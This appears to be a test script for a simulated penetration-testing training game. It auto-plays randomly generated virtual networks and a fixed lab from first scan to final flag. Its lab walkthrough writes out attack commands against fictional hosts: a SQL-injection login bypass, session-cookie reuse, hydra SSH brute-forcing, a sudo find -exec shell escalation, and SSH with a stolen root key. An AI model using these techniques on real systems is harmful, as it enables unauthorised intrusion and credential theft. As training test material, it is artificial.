/* Plays random networks from the first scan to the last flag, with real commands.
   node test/random.mjs [how many | code] [-v] */
import assert from 'node:assert/strict';
import './sql.mjs';
const { buildRandom, newCode, planOf, readCode, SIZES, TRICKS } = await import('../src/missions/random.js');
const { buildSandbox } = await import('../src/missions/sandbox.js');
const { Shell } = await import('../src/engine/shell.js');
const { strip } = await import('../src/engine/util.js');
const { Rng } = await import('../src/progress/rng.js');

const V = process.argv.includes('-v'),
  arg = process.argv.slice(2).find((a) => a !== '-v');
const nap = (ms) => new Promise((r) => setTimeout(r, ms));

function terminal(w) {
  const sh = new Shell(w, w.hosts.tayri, 'learner', {});
  return async (line, answers = []) => {
    const left = [...answers];
    let out = '';
    await sh.exec(line, {
      out: (s) => (out += strip(String(s))),
      prompt: async () => left.shift() ?? null,
      clear() {},
      edit() {},
    });
    if (V) console.log(`$ ${line}\n${out}`);
    return out;
  };
}

/* returns what went wrong, or nothing */
async function play(code) {
  const net = buildRandom(code, { speed: 0.0005 }),
    main = terminal(net.w);
  let cookie = '';
  try {
    for (const s of net.stages) {
      const desk = terminal(net.w);
      let out = '';
      for (const step of s.steps) {
        const line = step.c.replace('COOKIE', cookie);
        for (let i = 0; i < 200; i++) {
          out = await (step.desk ? desk : main)(line, step.a);
          if (!step.again || step.see.test(out)) break;
          await nap(10);
        }
        cookie = out.match(/session=([a-f0-9]{32})/)?.[1] || cookie;
        if (step.see && !step.see.test(out)) return `${s.title}: "${line}" printed\n${out}`;
      }
      if (!out.includes(s.flag)) return `${s.title}: no flag`;
    }
  } finally {
    net.w.dispose();
  }
}

/* the same numbers in every run, so a failure can be repeated */
const r = new Rng('random networks'),
  codes = [];
if (readCode(arg)) codes.push(readCode(arg));
else {
  const N = +arg || 120;
  while (codes.length < N) codes.push(newCode(SIZES[codes.length % 3], [], () => r.next()));
  /* and every trick at least once */
  for (const [kind, all] of Object.entries(TRICKS))
    for (const t of all)
      while (!codes.some((c) => [planOf(c)[kind]].flat().includes(t))) codes.push(newCode(4, [], () => r.next()));
}
const failed = [],
  queue = [...codes];
await Promise.all(
  Array.from({ length: V ? 1 : 12 }, async () => {
    while (queue.length) {
      const code = queue.shift(),
        why = await play(code).catch((e) => e.stack);
      if (why) failed.push(`${code} ${JSON.stringify(planOf(code))}\n  ${why}`);
    }
  }),
);
failed.slice(0, 5).forEach((f) => console.log(f));

if (codes.length > 1) {
  /* a code is the whole network */
  const shape = (c) => {
    const { w, targets, stages, range } = buildRandom(c),
      s = JSON.stringify([targets, stages, range, Object.values(w.hosts).map((h) => [h.name, h.ips])]);
    w.dispose();
    return s;
  };
  assert.equal(shape('K7QF-3'), shape('K7QF-3'));
  assert.notEqual(shape('K7QF-3'), shape('K7QG-3'));
  assert.equal(readCode(' k7qf 3 '), 'K7QF-3');
  for (const no of ['', 'K7QF', 'K7QF-9', 'hello there']) assert.equal(readCode(no), null);

  /* the last ways in are not repeated */
  for (let i = 0; i < 50; i++) {
    const recent = TRICKS.entry.slice(0, 3);
    assert.ok(!recent.includes(planOf(newCode(3, recent)).entry));
  }

  /* some machine is out of reach at first, and the map keeps quiet about it */
  for (const c of codes) {
    const { w } = buildRandom(c);
    for (const h of w.unseen) assert.ok(!w.hosts[h].ips.some((ip) => w.routable('10.10.14.5', ip)), `${c} ${h}`);
    assert.ok(w.unseen.size > 0 && !w.unseen.has('web01'), c);
    w.dispose();
  }

  /* the permanent lab can be finished too */
  for (let i = 0; i < 6; i++) {
    const { w, targets } = buildSandbox();
    w.speed = 0.0005;
    const main = terminal(w),
      desk = terminal(w);
    let all = '';
    const run = async (t, line, answers) => (all += await t(line, answers));
    const shop = 'http://shop.tayri.lab';
    const cookie = (await desk(`curl -i -d "user=admin'--" -d "pass=x" ${shop}/login`)).match(/session=(\w+)/)[1];
    await run(desk, `curl -b "session=${cookie}" ${shop}/admin`);
    await run(desk, `curl -b "session=${cookie}" "${shop}/invoice?id=1043"`);
    await run(desk, `curl ${shop}/backup/notes.txt`);
    await run(main, 'ssh deploy@shop.tayri.lab', ['dragon2025']);
    await run(main, 'cat user.txt');
    await run(main, 'ls; cat todo.txt');
    await run(main, 'sudo find /etc/hostname -exec /bin/bash \\;');
    await run(main, 'cat /root/root.txt');
    const found = await desk('hydra -l mira -P /usr/share/wordlists/common.txt ssh://files.tayri.lab');
    await run(main, 'ssh mira@files01', [found.match(/password: (\S+)/)?.[1]]);
    await run(main, 'cat notes.txt; sudo cat /root/root.txt /root/restore.txt');
    await run(main, 'sudo -i');
    await run(main, 'ssh -i /root/.ssh/db_key dba@db01');
    await run(main, 'sudo cat /root/flag.txt');
    for (const t of targets) assert.ok(all.includes(t.flag), `the permanent lab: ${t.name}`);
    w.dispose();
  }
}
console.log(
  `random networks: ${codes.length - failed.length}/${codes.length} solved from the first scan to the last flag`,
);
process.exit(failed.length ? 1 : 0);
